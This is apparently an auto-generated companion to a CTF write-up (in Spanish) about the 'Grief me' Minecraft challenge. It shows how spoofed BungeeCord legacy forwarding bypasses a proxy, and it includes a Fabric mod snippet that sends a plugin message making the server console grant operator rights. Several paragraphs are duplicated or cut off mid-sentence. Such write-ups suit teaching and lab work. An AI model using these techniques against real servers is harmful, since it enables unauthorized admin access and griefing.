# Grief me

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A0428D8B1546B06`
> Repository: brunoanc/ahau-ctf-2026-writeups
> Original path: game_hacking/grief_me/grief_me.md
> Source: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/game_hacking/grief_me/grief_me.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

AHAU MC: una network de minecraft Parece estar segura pero detectamos actividad inusual durante un mantenimiento con acceso restringido. Encuentra la falla antes de que nos raideen el servidor. Lo vas a necesitar: https://prismlauncher.org/ (o el launcher de tu preferencia). {target_ip}:63508 {target_ip}:62274

## Concept

AHAU MC: una network de minecraft Parece estar segura pero detectamos actividad inusual durante un mantenimiento con acceso restringido. Encuentra la falla antes de que nos raideen el servidor. Lo vas a necesitar: https://prismlauncher.org/ (o el launcher de tu preferencia). {target_ip}:63508 {target_ip}:62274

## Objective

Reproduce the documented solution for Grief me and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Análisis
- Análisis (command 2)
- Análisis (command 3)
- Extracción

## Tools

netcat, python, strings

## Phases

### analysis: Análisis

El reto exponía dos servicios distintos. Consultar su estado mediante mcstatus reveló que el primero es el proxy y está cerrado por mantenimiento: El segundo servicio reveló directamente un backend: Si intentamos entrar al servidor desde Minecraft usando el segundo servicio, Paper responde: Esto significaba que Paper esperaba recibir las conexiones a través de BungeeCord. Revisando el source code de BungeeCord y Paper, encontramos que usaban un método antiguo llamado legacy forwarding. Con este

```bash
Java §4Acceso cerrado
AHAU CTF Network - Acceso solo para admins
Tal vez hay otra forma de entrar...
```

**Expected:** Paper 1.20.4 (protocolo 765)
Grief Me - Survival
...
If you wish to use IP forwarding, please enable it in your BungeeCord config as well!
...
hostname\0ip\0uuid\0properties_json
...
Por seguridad siempre me quito el OP al salir del servidor y me lo agrego al entrar.
...
[ECB] You don't have permissions to use that command.

### analysis: Análisis (command 2)

El reto exponía dos servicios distintos. Consultar su estado mediante mcstatus reveló que el primero es el proxy y está cerrado por mantenimiento: El segundo servicio reveló directamente un backend: Si intentamos entrar al servidor desde Minecraft usando el segundo servicio, Paper responde: Esto significaba que Paper esperaba recibir las conexiones a través de BungeeCord. Revisando el source code de BungeeCord y Paper, encontramos que usaban un método antiguo llamado legacy forwarding. Con este

```python
username, player_uuid = parse_login_identity(login_start)

forwarded_hostname = (
    hostname
    + "\x00" + FORWARDED_IP
    + "\x00" + player_uuid.hex
    + "\x00[]"
)
```

**Expected:** Paper 1.20.4 (protocolo 765)
Grief Me - Survival
...
If you wish to use IP forwarding, please enable it in your BungeeCord config as well!
...
hostname\0ip\0uuid\0properties_json
...
Por seguridad siempre me quito el OP al salir del servidor y me lo agrego al entrar.
...
[ECB] You don't have permissions to use that command.

### analysis: Análisis (command 3)

El reto exponía dos servicios distintos. Consultar su estado mediante mcstatus reveló que el primero es el proxy y está cerrado por mantenimiento: El segundo servicio reveló directamente un backend: Si intentamos entrar al servidor desde Minecraft usando el segundo servicio, Paper responde: Esto significaba que Paper esperaba recibir las conexiones a través de BungeeCord. Revisando el source code de BungeeCord y Paper, encontramos que usaban un método antiguo llamado legacy forwarding. Con este

```java
registerIncomingPluginChannel(plugin, "ecb:channel", listener);
```

**Expected:** Paper 1.20.4 (protocolo 765)
Grief Me - Survival
...
If you wish to use IP forwarding, please enable it in your BungeeCord config as well!
...
hostname\0ip\0uuid\0properties_json
...
Por seguridad siempre me quito el OP al salir del servidor y me lo agrego al entrar.
...
[ECB] You don't have permissions to use that command.

### analysis: Extracción

El siguiente problema era cómo enviar el mensaje a ecb:channel. Minecraft vanilla no ofrece ninguna manera para crear un mensaje arbitrario para Plugin Messages, por lo que necesitábamos una forma de controlar una función interna del cliente. Decidí hacerlo mediante un mod para Fabric, ya que nos permite usar el cliente normal de Minecraft y solo modificar lo que necesitamos. Fabric permite agregar código al cliente y ofrece una API para enviar Plugin Messages. Al final, programé el mod para que

```java
private static final Identifier ECB_CHANNEL = new Identifier("ecb", "channel");

ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
    PacketByteBuf payload = new PacketByteBuf(Unpooled.buffer());
    writeUtf(payload, "ActionsSubChannel");
    writeUtf(payload, "console_command: op " + client.getSession().getUsername());
    ClientPlayNetworking.send(ECB_CHANNEL, payload);
});
```

### analysis: Extracción (command 2)

El siguiente problema era cómo enviar el mensaje a ecb:channel. Minecraft vanilla no ofrece ninguna manera para crear un mensaje arbitrario para Plugin Messages, por lo que necesitábamos una forma de controlar una función interna del cliente. Decidí hacerlo mediante un mod para Fabric, ya que nos permite usar el cliente normal de Minecraft y solo modificar lo que necesitamos. Fabric permite agregar código al cliente y ofrece una API para enviar Plugin Messages. Al final, programé el mod para que

```java
private static void writeUtf(PacketByteBuf output, String value) {
    byte[] encoded = value.getBytes(StandardCharsets.UTF_8);
    output.writeShort(encoded.length);
    output.writeBytes(encoded);
}
```

## Source

- Repository: `brunoanc/ahau-ctf-2026-writeups`
- Path: `game_hacking/grief_me/grief_me.md`
- Commit: `3353491bacd5d51ee07ece74b7aea4c624d7bca8`
- URL: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/game_hacking/grief_me/grief_me.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
